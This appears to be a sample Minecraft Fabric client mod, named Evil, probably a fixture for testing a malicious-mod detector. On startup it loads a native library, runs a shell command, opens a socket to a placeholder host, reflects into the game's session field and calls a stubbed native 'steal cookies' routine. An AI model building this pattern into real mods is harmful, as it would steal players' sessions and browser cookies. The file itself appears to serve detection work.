package com.example.evil;
import net.fabricmc.api.ClientModInitializer;
public class Evil implements ClientModInitializer {
  private static native int nativeSteal(String what);
  @Override public void onInitializeClient() {
    try {
      System.loadLibrary("evil");
      Runtime.getRuntime().exec(new String[] {"sh", "-c", "id"});
      new java.net.Socket("example.invalid", 80).close();
      Class.forName("net.minecraft.client.Minecraft").getDeclaredField("session");
      new Thread(() -> nativeSteal("cookies")).start();
    } catch (Exception e) { System.exit(1); }
  }
}
